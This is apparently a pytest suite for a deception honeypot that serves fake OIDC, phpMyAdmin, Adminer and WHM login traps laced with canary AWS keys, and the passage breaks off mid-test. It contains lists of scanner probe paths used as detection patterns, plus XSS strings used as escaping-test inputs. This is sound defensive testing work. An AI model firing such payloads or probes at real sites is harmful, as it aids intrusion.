    assert payload["_aws_metadata_signing_secret"].startswith("wJalrXUt")
    # Standard OIDC fields present + issuer reflects realm.
    assert payload["issuer"] == "https://idp.example/realms/master"
    assert payload["token_endpoint"].endswith("/token")
    assert payload["userinfo_endpoint"].endswith("/userinfo")  # OIDC-only
    assert "id_token_signing_alg_values_supported" in payload
    assert "claims_supported" in payload


def test_oidc_discovery_json_oauth_sibling_drops_oidc_only_fields():
    body = tbenv.render_oidc_discovery_json(
        FAKE_TRACEBIT, "idp.example", realm="",
        is_oauth_sibling=True, version="24.0.5",
    )
    payload = json.loads(body)
    # RFC-8414 OAuth metadata documents don't carry OIDC-only fields.
    assert "userinfo_endpoint" not in payload
    assert "id_token_signing_alg_values_supported" not in payload
    assert "claims_supported" not in payload
    # But the OAuth core fields + canary are still present.
    assert payload["token_endpoint"].endswith("/token")
    assert payload["_aws_metadata_signing_key_id"] == "AKIAFAKEEXAMPLE01"
    # Bare placement → bare issuer.
    assert payload["issuer"] == "https://idp.example"


def test_oidc_discovery_json_no_fixed_credential_literals():
    """The trap must never ship the same secret across sensors. With an
    empty Tracebit response (no AWS canary issued), the credential slots
    must be empty strings — never a hardcoded literal."""
    body = tbenv.render_oidc_discovery_json(
        {}, "idp.example", realm="", is_oauth_sibling=False, version="24.0.5",
    )
    payload = json.loads(body)
    assert payload["_aws_metadata_signing_key_id"] == ""
    assert payload["_aws_metadata_signing_secret"] == ""
    assert payload["_aws_metadata_session_token"] == ""


async def test_dispatch_oidc_discovery_embeds_canary(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/.well-known/openid-configuration",
        headers={"X-Forwarded-For": "203.0.113.151", "Host": "idp.example"},
    )
    assert resp.status == 200
    assert resp.headers.get("Content-Type", "").startswith("application/json")
    payload = json.loads(await resp.text())
    assert payload["_aws_metadata_signing_key_id"] == "AKIAFAKEEXAMPLE01"
    assert payload["issuer"] == "https://idp.example"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "oidc-discovery"
    assert entry["oidcDiscoveryKind"] == "openid-configuration"
    assert entry["oidcDiscoveryRealm"] == ""
    assert "aws" in entry["canaryTypes"]


async def test_dispatch_oidc_discovery_keycloak_realm_path(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/auth/realms/master/.well-known/openid-configuration",
        headers={"X-Forwarded-For": "203.0.113.152", "Host": "idp.example"},
    )
    assert resp.status == 200
    payload = json.loads(await resp.text())
    assert payload["issuer"] == "https://idp.example/realms/master"
    # Token endpoint should reflect the realm structure.
    assert "/realms/master/protocol/openid-connect/token" in payload["token_endpoint"]

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "oidc-discovery"
    assert entry["oidcDiscoveryRealm"] == "master"


async def test_dispatch_oidc_discovery_oauth_sibling_variant(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/.well-known/oauth-authorization-server",
        headers={"X-Forwarded-For": "203.0.113.153", "Host": "idp.example"},
    )
    assert resp.status == 200
    payload = json.loads(await resp.text())
    # RFC-8414 — no OIDC-only fields.
    assert "userinfo_endpoint" not in payload
    assert "claims_supported" not in payload
    assert payload["token_endpoint"].endswith("/token")
    assert payload["_aws_metadata_signing_key_id"] == "AKIAFAKEEXAMPLE01"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["oidcDiscoveryKind"] == "oauth-authorization-server"


async def test_dispatch_oidc_discovery_url_encoded_slash_prefix(flux_client, monkeypatch):
    """`/%2F.well-known/...` is a common scanner WAF-bypass variant — it
    must collapse to the canonical path and route to the same handler."""
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/%2F.well-known/openid-configuration",
        headers={"X-Forwarded-For": "203.0.113.154", "Host": "idp.example"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "oidc-discovery"


async def test_dispatch_oidc_discovery_disabled_falls_through(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "OIDC_DISCOVERY_ENABLED", False)
    resp = await flux_client.get(
        "/.well-known/openid-configuration",
        headers={"X-Forwarded-For": "203.0.113.155"},
    )
    if _log_entries(flux_client.log_path):
        entry = _log_entries(flux_client.log_path)[-1]
        assert entry.get("result") != "oidc-discovery"


async def test_dispatch_oidc_discovery_no_api_key_skips_trap(flux_client, monkeypatch):
    """Without TRACEBIT_API_KEY the trap must not claim the path —
    every other canary-backed trap follows this convention so the
    keyless smoke deployment doesn't emit credential-shaped 200s with
    empty AKIA fields that would burn the deception on first hit."""
    monkeypatch.setattr(tbenv, "API_KEY", "")
    resp = await flux_client.get(
        "/.well-known/openid-configuration",
        headers={"X-Forwarded-For": "203.0.113.156"},
    )
    if _log_entries(flux_client.log_path):
        entry = _log_entries(flux_client.log_path)[-1]
        assert entry.get("result") != "oidc-discovery"


# --- Fake phpMyAdmin login trap ------------------------------------------

def test_phpmyadmin_enabled_by_default():
    assert tbenv.PHPMYADMIN_ENABLED


@pytest.mark.parametrize("path", [
    # Canonical install dirs (the four highest-volume misses in the
    # corpus walkthrough that motivated the trap).
    "/phpmyadmin/",
    "/phpMyAdmin/",
    "/PMA/",
    "/pma/",
    "/myadmin/",
    "/phpmyadmin",
    # Deep paths scanner dictionaries walk inside the install dir.
    "/phpmyadmin/index.php",
    "/phpMyAdmin/index.php",
    "/PMA/index.php",
    "/myadmin/index.php",
    "/phpmyadmin/sql.php",
    "/phpmyadmin/setup/index.php",
    "/PMA/setup/",
    # Less-common aliases that still show up in dictionaries.
    "/dbadmin/",
    "/mysql/",
    "/mysqladmin/",
    "/sqladmin/",
    "/admin/phpmyadmin/",
    "/admin/pma/",
    "/web/phpmyadmin/",
    # Per-version directories — scanners blindly walk every minor
    # release suffix because some installs leave them in place.
    "/phpmyadmin4.8.1/",
    "/phpmyadmin-5.2.1/",
    "/phpMyAdmin4.7.0/",
    "/PMA2018/",
    "/pma_5.2/",
    # Deep paths under per-version directories — the regex used to
    # stop at `/?$` and let `/phpMyAdmin-2/index.php` fall through.
    "/phpMyAdmin-2/index.php",
    "/phpmyadmin2/index.php",
    "/phpMyAdmin2/sql.php",
    "/PMA2018/setup/",
    # Hyphenated-base aliases scanner dictionaries fan out across.
    "/php-my-admin/index.php",
    "/php-myadmin/index.php",
    "/mysql-admin/index.php",
])
def test_phpmyadmin_path_matches_observed_probes(path):
    assert tbenv.is_phpmyadmin_path(path), f"expected match: {path}"


@pytest.mark.parametrize("path", [
    "/",
    "/index.php",
    "/wp-login.php",
    "/admin/",
    "/phpunit/",
    "/phpinfo.php",
    "/db.sql",
    "/database.sql",
    # Word boundary — `/myadminpanel/` is not a PMA alias.
    "/myadminpanel/",
])
def test_phpmyadmin_path_non_match(path):
    assert not tbenv.is_phpmyadmin_path(path), f"unexpected match: {path}"


def test_phpmyadmin_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "PHPMYADMIN_ENABLED", False)
    assert not tbenv.is_phpmyadmin_path("/phpmyadmin/index.php")


def test_phpmyadmin_login_html_no_fixed_credential_literals():
    """Per the flux design principle, every credential-shaped field must
    be per-hit unique. The login HTML carries a hidden form token + a
    session cookie; the token in the rendered body must be the one we
    pass in, not a hardcoded literal."""
    body_a = tbenv.render_phpmyadmin_login_html(version="5.2.1", token="aaaaaaaa")
    body_b = tbenv.render_phpmyadmin_login_html(version="5.2.1", token="bbbbbbbb")
    assert b'name="token" value="aaaaaaaa"' in body_a
    assert b'name="token" value="bbbbbbbb"' in body_b
    assert body_a != body_b


def test_phpmyadmin_login_html_echoes_submitted_user_safely():
    """On a re-render after a failed POST, the submitted username gets
    echoed back into the form field — real PMA does this, and it makes
    the trap look stateful. Reflected user input MUST be HTML-escaped."""
    body = tbenv.render_phpmyadmin_login_html(
        version="5.2.1", token="t", submitted_user='<script>x</script>',
    )
    assert b'&lt;script&gt;x&lt;/script&gt;' in body
    assert b'<script>x</script>' not in body


def test_phpmyadmin_extract_creds_records_no_plaintext_password():
    """We log the username + password length, never the password itself."""
    body = b"pma_username=root&pma_password=hunter2&server=1&token=abc"
    fields = tbenv.extract_phpmyadmin_creds(
        body, "application/x-www-form-urlencoded",
    )
    assert fields["pma_username"] == "root"
    assert fields["hasPwd"] == "true"
    assert fields["pwdLen"] == "7"
    assert fields["server"] == "1"
    assert fields["token"] == "abc"
    # Password value itself is not stored.
    assert "pma_password" not in fields


async def test_dispatch_phpmyadmin_get_renders_login(flux_client, monkeypatch):
    resp = await flux_client.get(
        "/phpmyadmin/",
        headers={"X-Forwarded-For": "203.0.113.200"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b'name="pma_username"' in body
    assert b'name="pma_password"' in body
    # Per-hit token + session cookie.
    cookie = resp.headers.get("Set-Cookie", "")
    assert cookie.startswith("phpMyAdmin=")
    assert "HttpOnly" in cookie
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "phpmyadmin-login"
    assert entry["phpMyAdminMethod"] == "GET"
    assert entry["phpMyAdminPath"] == "/phpmyadmin/"
    assert entry["clientIp"] == "203.0.113.200"


async def test_dispatch_phpmyadmin_setup_probe_gets_distinct_result(flux_client):
    resp = await flux_client.get(
        "/phpmyadmin/setup/index.php",
        headers={"X-Forwarded-For": "203.0.113.201"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "phpmyadmin-setup-probe"


async def test_dispatch_phpmyadmin_post_captures_credentials(flux_client):
    body = b"pma_username=admin&pma_password=correcthorsebatterystaple&server=1&token=xyz"
    resp = await flux_client.post(
        "/PMA/index.php",
        data=body,
        headers={
            "X-Forwarded-For": "203.0.113.202",
            "Content-Type": "application/x-www-form-urlencoded",
            "Cookie": "phpMyAdmin=oldsession",
        },
    )
    assert resp.status == 200
    page = await resp.read()
    # The error message renders on the re-served form.
    assert b"Cannot log in to the MySQL server" in page
    # And the submitted username is echoed back into the value attribute.
    assert b'value="admin"' in page
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "phpmyadmin-credential-post"
    assert entry["phpMyAdminUsername"] == "admin"
    assert entry["phpMyAdminHasPwd"] is True
    assert entry["phpMyAdminPwdLen"] == "25"
    assert entry["phpMyAdminServer"] == "1"
    assert entry["phpMyAdminSessionCookiePresent"] is True


async def test_dispatch_phpmyadmin_disabled_falls_through(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "PHPMYADMIN_ENABLED", False)
    resp = await flux_client.get(
        "/phpmyadmin/",
        headers={"X-Forwarded-For": "203.0.113.203"},
    )
    assert resp.status == 404
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "not-handled"


async def test_dispatch_phpmyadmin_head_returns_empty_body(flux_client):
    resp = await flux_client.head(
        "/phpmyadmin/",
        headers={"X-Forwarded-For": "203.0.113.204"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert body == b""
    # Content-Length still reflects the GET body size — same as real PMA.
    assert int(resp.headers.get("Content-Length", "0")) > 0
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "phpmyadmin-login"
    assert entry["phpMyAdminMethod"] == "HEAD"


async def test_dispatch_phpmyadmin_no_api_key_still_serves(flux_client, monkeypatch):
    """Unlike the canary-backed traps, phpMyAdmin doesn't need the
    Tracebit API key — the trap captures already-submitted creds and
    issues no canary, so keyless deployments still get the credential-
    capture signal."""
    monkeypatch.setattr(tbenv, "API_KEY", "")
    resp = await flux_client.get(
        "/phpmyadmin/",
        headers={"X-Forwarded-For": "203.0.113.205"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "phpmyadmin-login"


# --- Fake Adminer login trap --------------------------------------------

def test_adminer_enabled_by_default():
    assert tbenv.ADMINER_ENABLED


@pytest.mark.parametrize("path", [
    "/adminer.php",
    "/adminer/adminer.php",
    "/adminer/index.php",
    "/adminer/",
    "/adminer",
    "/admin/adminer.php",
    "/admin/adminer/adminer.php",
    "/db/adminer.php",
    "/database/adminer.php",
    "/mysql/adminer.php",
    "/tools/adminer.php",
    "/tools/adminer/adminer.php",
    "/backup/adminer.php",
    "/_adminer/adminer.php",
    "/wp-content/plugins/adminer/adminer.php",
    "/adminer-4.8.1.php",
    "/adminer-4.7.9.php",
    # Spellings that used to fall through to the router's 404: underscore-
    # prefixed drop names, remaining webroot prefixes, and the
    # missing-separator typo dictionary generators produce.
    "/_adminer.php",
    "/_adminer/",
    "/_adminer/index.php",
    "/adminadminer.php",
    "/web/adminer.php",
    "/data/adminer.php",
    "/php/adminer.php",
    "/public/adminer.php",
    # Case-insensitive.
    "/Adminer.php",
    "/ADMINER/adminer.php",
    # Query strings must be stripped before match.
    "/adminer.php?server=localhost",
    "/adminer/adminer.php?db=prod",
])
def test_adminer_path_matches_observed_probes(path):
    assert tbenv.is_adminer_path(path), f"expected match: {path}"


@pytest.mark.parametrize("path", [
    "/",
    "/index.php",
    "/wp-login.php",
    "/adminer.php.bak",
    "/notadminer.php",
    "/adminerX/",
    "/adminer-notaversion.php",
])
def test_adminer_path_non_match(path):
    assert not tbenv.is_adminer_path(path), f"unexpected match: {path}"


def test_adminer_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "ADMINER_ENABLED", False)
    assert not tbenv.is_adminer_path("/adminer.php")


def test_adminer_login_html_no_fixed_credential_literals():
    """The bare GET login page never carries fixed credential-shaped
    literals. Every value that shows up (token, submitted-field echo)
    is per-hit synthetic. The canary is only embedded on the POST
    error re-serve, so a bare-GET banner-grab never harvests it."""
    body_1 = tbenv.render_adminer_login_html(version="4.8.1", token="a" * 32)
    body_2 = tbenv.render_adminer_login_html(version="4.8.1", token="b" * 32)
    # Token bytes vary; nothing else on the bare-GET does.
    assert b"a" * 32 in body_1
    assert b"b" * 32 in body_2
    # No AWS canary marker on the bare-GET page — must ship only on POST.
    assert b"AKIA" not in body_1
    assert b"AKIA" not in body_2
    # Form field names match real Adminer.
    assert b'name="auth[username]"' in body_1
    assert b'name="auth[password]"' in body_1
    assert b'name="auth[server]"' in body_1
    assert b'name="auth[db]"' in body_1
    assert b'name="auth[driver]"' in body_1
    assert b'name="auth[permanent]"' in body_1


def test_adminer_login_html_embeds_canary_on_error_reserve():
    """On the POST re-serve after credential capture, the AWS canary
    lands in the `<datalist>` server-history preset — grep-by-AKIA
    scrapers harvest it. Bare GET does not carry the canary; only
    POST does."""
    body = tbenv.render_adminer_login_html(
        version="4.8.1", token="x" * 32,
        aws=FAKE_TRACEBIT["aws"],
        error="Invalid credentials.",
        submitted_user="admin",
    )
    # Error notice renders on POST re-serve.
    assert b"Invalid credentials." in body
    # Canary lands inside the server-history datalist.
    assert b'data-aws-key="AKIAFAKEEXAMPLE01"' in body
    assert b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    # And the submitted username is echoed back into the value attribute.
    assert b'value="admin"' in body


def test_adminer_login_html_html_escapes_submitted_fields():
    """A malicious submitted username / server / db must not break out
    of the value attribute. All three carry the same escape treatment."""
    body = tbenv.render_adminer_login_html(
        version="4.8.1", token="1" * 32,
        submitted_user='"><script>alert(1)</script>',
        submitted_server='<img src=x onerror=1>',
        submitted_db='"><b>',
    ).decode("utf-8", errors="replace")
    assert "<script>" not in body
    assert "&quot;&gt;&lt;script&gt;" in body
    assert "&lt;img src=x onerror=1&gt;" in body


def test_adminer_extract_creds_records_no_plaintext_password():
    """We log the username + password length, never the password itself."""
    body = (
        b"auth%5Bdriver%5D=server"
        b"&auth%5Bserver%5D=localhost"
        b"&auth%5Busername%5D=root"
        b"&auth%5Bpassword%5D=hunter2"
        b"&auth%5Bdb%5D=production"
        b"&auth%5Bpermanent%5D=1"
        b"&token=abc123"
    )
    fields = tbenv.extract_adminer_creds(
        body, "application/x-www-form-urlencoded",
    )
    assert fields["auth_username"] == "root"
    assert fields["auth_server"] == "localhost"
    assert fields["auth_db"] == "production"
    assert fields["auth_driver"] == "server"
    assert fields["auth_permanent"] == "1"
    assert fields["hasPwd"] == "true"
    assert fields["pwdLen"] == "7"
    assert fields["token"] == "abc123"
    # Password value itself is not stored.
    assert "auth_password" not in fields
    assert b"hunter2" not in str(fields).encode()


def test_adminer_extract_creds_bracket_notation():
    """Some clients send raw `auth[foo]` (not URL-encoded brackets).
    Both shapes must extract to the same normalized field names."""
    body = b"auth[username]=root&auth[password]=hunter2&auth[server]=localhost"
    fields = tbenv.extract_adminer_creds(
        body, "application/x-www-form-urlencoded",
    )
    assert fields["auth_username"] == "root"
    assert fields["auth_server"] == "localhost"
    assert fields["hasPwd"] == "true"


async def test_dispatch_adminer_get_renders_login(flux_client, monkeypatch):
    resp = await flux_client.get(
        "/adminer.php",
        headers={"X-Forwarded-For": "203.0.113.210"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b'name="auth[username]"' in body
    assert b'name="auth[password]"' in body
    assert b'name="auth[server]"' in body
    # Per-hit token + session cookie.
    cookie = resp.headers.get("Set-Cookie", "")
    assert cookie.startswith("adminer_sid_")
    assert "HttpOnly" in cookie
    # Bare-GET must never carry the canary.
    assert b"AKIA" not in body
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "adminer-login"
    assert entry["adminerMethod"] == "GET"
    assert entry["adminerPath"] == "/adminer.php"
    assert entry["clientIp"] == "203.0.113.210"


async def test_dispatch_adminer_post_captures_credentials_and_ships_canary(
    flux_client, monkeypatch,
):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    body = (
        b"auth%5Bdriver%5D=server"
        b"&auth%5Bserver%5D=localhost"
        b"&auth%5Busername%5D=admin"
        b"&auth%5Bpassword%5D=correcthorsebatterystaple"
        b"&auth%5Bdb%5D=prod"
        b"&auth%5Bpermanent%5D=1"
        b"&token=xyz"
    )
    resp = await flux_client.post(
        "/adminer/adminer.php",
        data=body,
        headers={
            "X-Forwarded-For": "203.0.113.211",
            "Content-Type": "application/x-www-form-urlencoded",
            "Cookie": "adminer_sid_abcd=oldsession",
        },
    )
    assert resp.status == 200
    page = await resp.read()
    # Error notice on the re-served form.
    assert b"Invalid credentials." in page
    # Submitted username echoed back.
    assert b'value="admin"' in page
    # And the AWS canary lands in the datalist history preset.
    assert b"AKIAFAKEEXAMPLE01" in page
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "adminer-credential-post"
    assert entry["adminerUsername"] == "admin"
    assert entry["adminerServer"] == "localhost"
    assert entry["adminerDb"] == "prod"
    assert entry["adminerDriver"] == "server"
    assert entry["adminerHasPwd"] is True
    assert entry["adminerPwdLen"] == "25"
    assert entry["adminerPermanent"] is True
    assert entry["adminerSessionCookiePresent"] is True
    assert "aws" in entry["canaryTypes"]


async def test_dispatch_adminer_post_without_api_key_still_captures(flux_client, monkeypatch):
    """Keyless deployments still get the credential-capture signal; the
    canary slot just goes empty. The POST error re-serve renders without
    a canary marker in that case."""
    monkeypatch.setattr(tbenv, "API_KEY", "")
    body = b"auth%5Busername%5D=root&auth%5Bpassword%5D=toor"
    resp = await flux_client.post(
        "/adminer.php",
        data=body,
        headers={
            "X-Forwarded-For": "203.0.113.212",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    page = await resp.read()
    assert b"Invalid credentials." in page
    # No canary — API key wasn't set.
    assert b"AKIA" not in page
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "adminer-credential-post"
    assert entry["adminerUsername"] == "root"
    assert entry["adminerHasPwd"] is True


async def test_dispatch_adminer_disabled_falls_through(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "ADMINER_ENABLED", False)
    # With adminer off, `/adminer.php` is a genuinely unclaimed root-level
    # `.php` name, so the shell-jacking sweep gate would observe it. Disable
    # the gate so this test stays about the adminer dispatch alone.
    monkeypatch.setattr(tbenv, "WEBSHELL_SWEEP_ENABLED", False)
    resp = await flux_client.get(
        "/adminer.php",
        headers={"X-Forwarded-For": "203.0.113.213"},
    )
    assert resp.status == 404
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "not-handled"


async def test_dispatch_adminer_head_returns_empty_body(flux_client):
    resp = await flux_client.head(
        "/adminer.php",
        headers={"X-Forwarded-For": "203.0.113.214"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert body == b""
    # Content-Length still reflects the GET body size — same as real Adminer.
    assert int(resp.headers.get("Content-Length", "0")) > 0
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "adminer-login"
    assert entry["adminerMethod"] == "HEAD"


# --- Fake cPanel / WHM login trap ---------------------------------------

def test_whm_enabled_by_default():
    assert tbenv.WHM_ENABLED


@pytest.mark.parametrize("path", [
    "/whm",
    "/whm/",
    "/whm/index",
    "/2086/",
    "/2086/login",
    "/2086/login/",
    "/2087/",
    "/2087/login/",
    "/cpanel",
    "/cpanel/",
    "/2082/",
    "/2083/",
    "/session/login",
    "/session/login/",
    # Case-insensitive.
    "/WHM",
    "/CPanel/",
    # Query strings must be stripped before match.
    "/whm?login_theme=cpanel",
    "/session/login/?goto_uri=%2Fwhm%2F",
    # cpsess-tokenised post-redirect landings — the shape real cpsrvd
    # sends after `/whm` → 302 → `/cpsess<hex>/session/login/`.
    "/cpsess1234567890abcdef1234567890abcdef/whm/",
    "/cpsess1234567890abcdef1234567890abcdef/session/login/",
    "/cpsessabcdef1234567890abcdef1234567890/cpanel/",
    # cpsess with a deep sub-path (real cpsrvd routes many WHM subtrees).
    "/cpsess1234567890abcdef1234567890abcdef/whm/scripts2/logout",
    # cpsrvd proxy-subdomain entry points (service-subdomain access rather
    # than port-based). These reached the 404 fallback before.
    "/___proxy_subdomain_whm",
    "/___proxy_subdomain_whm/login",
    "/___proxy_subdomain_whm/login/",
    "/___proxy_subdomain_cpanel",
    "/___proxy_subdomain_cpanel/login",
    "/___proxy_subdomain_webmail/",
    "/openid_connect/cpanelid",
    # Case/query handling applies to the proxy prefixes too.
    "/___PROXY_SUBDOMAIN_WHM/login",
    "/___proxy_subdomain_whm/login/?goto_uri=%2Fwhm%2F",
])
def test_whm_path_matches_observed_probes(path):
    assert tbenv.is_whm_path(path), f"expected match: {path}"


@pytest.mark.parametrize("path", [
    "/",
    "/wp-login.php",
    "/adminer.php",
    "/login",  # bare /login is too generic; only WHM-specific aliases match
    "/login/",
    "/whmcs",   # WHMCS is a different product; must not collide
    "/whmcs/",
    "/whm-config",
    "/whmscripts",
    # cpsess with too-short hex (< 16 chars) or non-hex must not match
    "/cpsessABC/whm/",
    "/cpsessXYZ1234567890/whm/",
    "/cpsess/whm/",
    # Proxy-subdomain prefix must stay exact — no generic prefix match.
    "/___proxy_subdomain_",
    "/___proxy_subdomain_whmcs",
    "/___proxy_subdomain_whm/scripts2/logout",
    "/openid_connect",
    "/openid_connect/other",
])
def test_whm_path_non_match(path):
    assert not tbenv.is_whm_path(path), f"unexpected match: {path}"


def test_whm_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "WHM_ENABLED", False)
    assert not tbenv.is_whm_path("/whm")
    assert not tbenv.is_whm_path("/cpsess1234567890abcdef1234567890abcdef/whm/")


def test_whm_login_html_no_fixed_credential_literals():
    """No fixed credential-shaped literals anywhere in the rendered
    page. Every value that varies (cpsess token, per-hit username
    echo) is a synthetic passed in by the handler; the page body
    itself carries no hard-coded secret."""
    body_1 = tbenv.render_whm_login_html(
        version="11.126.0.5", cpsess="a" * 32, hostname="server-01",
    )
    body_2 = tbenv.render_whm_login_html(
        version="11.126.0.5", cpsess="b" * 32, hostname="server-02",
    )
    # cpsess token bytes vary per hit.
    assert b"cpsess" + b"a" * 32 in body_1
    assert b"cpsess" + b"b" * 32 in body_2
    # WHM has no natural credential slot on the login page, so no
    # canary marker should ever appear here (unlike Adminer, which
    # embeds one in the datalist history).
    assert b"AKIA" not in body_1
    assert b"AKIA" not in body_2
    # Real WHM login-form field names.
    assert b'name="user"' in body_1
    assert b'name="pass"' in body_1
    assert b'name="goto_uri"' in body_1
    assert b'name="goto_app"' in body_1
    # Real WHM branding + version echoed in the footer.
    assert b"WebHost Manager" in body_1
    assert b"11.126.0.5" in body_1


def test_whm_login_html_error_reserve_echoes_username():
    """On the POST re-serve after credential capture, the error notice
    renders and the submitted username is echoed back into the value
    attribute the way real cpsrvd does."""
    body = tbenv.render_whm_login_html(
        version="11.126.0.5", cpsess="x" * 32, hostname="server-03",
        error="The login is invalid.",
        submitted_user="root",
    )
    assert b"The login is invalid." in body
    assert b'value="root"' in body


def test_whm_login_html_html_escapes_submitted_fields():
    """A malicious submitted username / hostname / goto_uri must not
    break out of the value attribute."""
    body = tbenv.render_whm_login_html(
        version="11.126.0.5", cpsess="1" * 32, hostname='"><script>',
        goto_uri='"><b>',
        submitted_user='"><script>alert(1)</script>',
    ).decode("utf-8", errors="replace")
    assert "<script>" not in body
    assert "&quot;&gt;&lt;script&gt;" in body


def test_whm_extract_creds_records_no_plaintext_password():
    """We log the username + password length, never the password itself."""
    body = (
        b"user=root"
        b"&pass=hunter2"
        b"&goto_uri=%2Fwhm%2F"
        b"&goto_app=whostmgrd"
    )
    fields = tbenv.extract_whm_creds(
        body, "application/x-www-form-urlencoded",
    )
    assert fields["user"] == "root"
    assert fields["hasPwd"] == "true"
    assert fields["pwdLen"] == "7"
    assert fields["goto_uri"] == "/whm/"
    assert fields["goto_app"] == "whostmgrd"
    # Password value itself is not stored.
    assert "pass" not in fields
    assert b"hunter2" not in str(fields).encode()


async def test_dispatch_whm_get_renders_login(flux_client):
    resp = await flux_client.get(
        "/whm",
        headers={"X-Forwarded-For": "203.0.113.220"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b'name="user"' in body
    assert b'name="pass"' in body
    assert b"WebHost Manager" in body
    # Per-hit cprelogin cookie.
    cookie = resp.headers.get("Set-Cookie", "")
    assert cookie.startswith("cprelogin=")
    assert "HttpOnly" in cookie
    # Real cpsrvd banner.
    assert resp.headers.get("Server", "").startswith("cpsrvd/")
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "whm-login"
    assert entry["whmMethod"] == "GET"
    assert entry["whmPath"] == "/whm"
    assert entry["clientIp"] == "203.0.113.220"


async def test_dispatch_whm_post_captures_credentials(flux_client):
    body = (
        b"user=admin&pass=correcthorsebatterystaple"
        b"&goto_uri=%2Fwhm%2F&goto_app=whostmgrd"
    )
    resp = await flux_client.post(
        "/whm/",
        data=body,
        headers={
            "X-Forwarded-For": "203.0.113.221",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    page = await resp.read()
    assert b"The login is invalid." in page
    assert b'value="admin"' in page
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "whm-credential-post"
    assert entry["whmUsername"] == "admin"
    assert entry["whmHasPwd"] is True
    assert entry["whmPwdLen"] == "25"
    assert entry["whmGotoApp"] == "whostmgrd"


async def test_dispatch_whm_cpsess_preserves_token(flux_client):
    """When the scanner hits a `/cpsess<hex>/...` alias directly, the
    same cpsess token flows through the login form action so a
    follow-on POST keeps the same session context — matches real
    cpsrvd's session-preserving behaviour."""
    cpsess = "abcdef1234567890" * 2  # 32-hex
    resp = await flux_client.get(
        f"/cpsess{cpsess}/session/login/",
        headers={"X-Forwarded-For": "203.0.113.222"},
    )
    assert resp.status == 200
    body = await resp.read()
    # cpsess token from the URL is preserved in the form action.
    assert f"/cpsess{cpsess}/login/".encode() in body
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "whm-login"
    assert entry["whmCpsessFromPath"] is True


async def test_dispatch_whm_disabled_falls_through(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "WHM_ENABLED", False)
    resp = await flux_client.get(
        "/whm",
        headers={"X-Forwarded-For": "203.0.113.223"},
    )
    assert resp.status == 404
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "not-handled"


async def test_dispatch_whm_head_returns_empty_body(flux_client):
    resp = await flux_client.head(
        "/whm",
        headers={"X-Forwarded-For": "203.0.113.224"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert body == b""
    assert int(resp.headers.get("Content-Length", "0")) > 0
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "whm-login"
    assert entry["whmMethod"] == "HEAD"


# --- /.DS_Store filesystem-metadata leak trap ---------------------------


def test_ds_store_enabled_by_default():
    assert tbenv.DS_STORE_ENABLED


def test_ds_store_default_paths_match_observed_probes():
    for path in ("/.DS_Store", "/.ds_store", "/.DS_Store/"):
        assert tbenv.is_ds_store_path(path), f"expected match: {path}"


def test_ds_store_path_non_match():
    for path in (
        "/",
        "/.env",
        "/.DS_Store.bak",           # a suffix-appended name is not the exact leak
        "/wp-content/.DS_Store",    # deep-tree copies are out of scope for v1
        "/DS_Store",                # no leading dot — a scanner asking for this
                                    # is not actually looking at the leaked file
    ):
        assert not tbenv.is_ds_store_path(path), f"unexpected match: {path}"


def test_ds_store_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "DS_STORE_ENABLED", False)
    assert not tbenv.is_ds_store_path("/.DS_Store")


def test_render_ds_store_body_has_magic_and_entries():
    body = tbenv.render_ds_store_body((".env", "backup.zip", "wp-admin"))
    # File(1) / magic classifiers look at the first 8 bytes to tag this
